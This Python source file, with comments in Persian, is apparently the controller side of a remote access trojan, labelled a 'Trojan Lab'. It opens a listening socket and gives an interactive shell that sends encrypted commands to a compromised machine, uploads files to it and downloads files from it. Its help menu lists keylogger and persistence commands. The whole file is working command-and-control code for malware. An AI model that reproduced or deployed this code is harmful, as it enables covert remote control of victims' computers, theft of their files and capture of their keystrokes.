import socket
import threading
import json
import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from utils.encrypt import encrypt_message, decrypt_message

class Listener:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.socket = None
        self.client = None
        self.running = False
        
    def start(self):
        """شروع شنود"""
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.socket.bind((self.host, self.port))
            self.socket.listen(1)
            print(f"[+] Listening on {self.host}:{self.port}")
            self.running = True
            
            print("[*] Waiting for connection...")
            self.client, addr = self.socket.accept()
            print(f"[+] Connection established from {addr}")
            
            self.interactive_shell()
            
        except KeyboardInterrupt:
            print("\n[!] Interrupted by user")
        except Exception as e:
            print(f"[-] Error: {e}")
        finally:
            self.stop()
    
    def interactive_shell(self):
        """پوسته تعاملی برای کنترل تروجان"""
        while self.running:
            try:
                # گرفتن فرمان از کاربر
                command = input("Trojan> ")
                
                if command.lower() == 'exit':
                    # ارسال فرمان exit به تروجان
                    encrypted = encrypt_message("exit")
                    self.client.send(encrypted)
                    print("[+] Exiting...")
                    break
                
                if command.lower() == 'help':
                    self.show_help()
                    continue
                
                if command.lower().startswith('upload '):
                    # آپلود فایل به سیستم قربانی
                    filename = command[7:].strip()
                    self.handle_upload(filename)
                    continue
                
                if command.lower().startswith('download '):
                    # دانلود فایل از سیستم قربانی
                    filename = command[9:].strip()
                    self.handle_download(filename)
                    continue
                
                # ارسال فرمان عادی
                encrypted_cmd = encrypt_message(command)
                self.client.send(encrypted_cmd)
                
                # دریافت پاسخ
                encrypted_response = self.client.recv(4096)
                if not encrypted_response:
                    break
                
                response = decrypt_message(encrypted_response)
                print(response)
                
            except Exception as e:
                print(f"[-] Error: {e}")
                break
    
    def handle_upload(self, filename):
        """آپلود فایل به سیستم قربانی"""
        try:
            if not os.path.exists(filename):
                print(f"[-] File not found: {filename}")
                return
            
            # خوندن فایل
            with open(filename, 'rb') as f:
                file_data = f.read()
            
            # ارسال فرمان آپلود
            cmd = f"upload {filename}"
            self.client.send(encrypt_message(cmd))
            
            # ارسال سایز فایل و داده‌ها
            self.client.send(str(len(file_data)).encode())
            self.client.send(file_data)
            
            # دریافت تایید
            response = decrypt_message(self.client.recv(4096))
            print(response)
            
        except Exception as e:
            print(f"[-] Upload failed: {e}")
    
    def handle_download(self, filename):
        """دانلود فایل از سیستم قربانی"""
        try:
            # ارسال فرمان دانلود
            cmd = f"download {filename}"
            self.client.send(encrypt_message(cmd))
            
            # دریافت سایز فایل
            size_data = self.client.recv(1024)
            try:
                file_size = int(size_data.decode())
            except:
                # اگر خطا بود، احتمالا پیام خطا دریافت شده
                response = decrypt_message(size_data)
                print(response)
                return
            
            # دریافت داده‌های فایل
            received = 0
            file_data = b''
            while received < file_size:
                chunk = self.client.recv(4096)
                if not chunk:
                    break
                file_data += chunk
                received += len(chunk)
            
            # ذخیره فایل
            with open(f"downloaded_{filename}", 'wb') as f:
                f.write(file_data)
            
            print(f"[+] File downloaded: downloaded_{filename}")
            
        except Exception as e:
            print(f"[-] Download failed: {e}")
    
    def show_help(self):
        """نمایش راهنما"""
        help_text = """
        ============ TROJAN LAB - HELP ============
        help                 - Show this help
        exit                 - Exit and close connection
        whoami               - Show current user
        ipconfig             - Show network info
        dir / ls             - List directory contents
        cd <path>            - Change directory
        upload <file>        - Upload file to victim
        download <file>      - Download file from victim
        keylog_start         - Start keylogger
        keylog_stop          - Stop keylogger
        keylog_get           - Get keylogger logs
        persist              - Make trojan persistent
        ===========================================
        """
        print(help_text)
    
    def stop(self):
        """متوقف کردن شنود"""
        self.running = False
        if self.client:
            self.client.close()
        if self.socket:
            self.socket.close()
        print("[+] Listener stopped")

if __name__ == "__main__":
    import json
    with open('config/settings.json', 'r') as f:
        config = json.load(f)
    
    listener = Listener(config['SERVER_IP'], config['SERVER_PORT'])
    listener.start()
    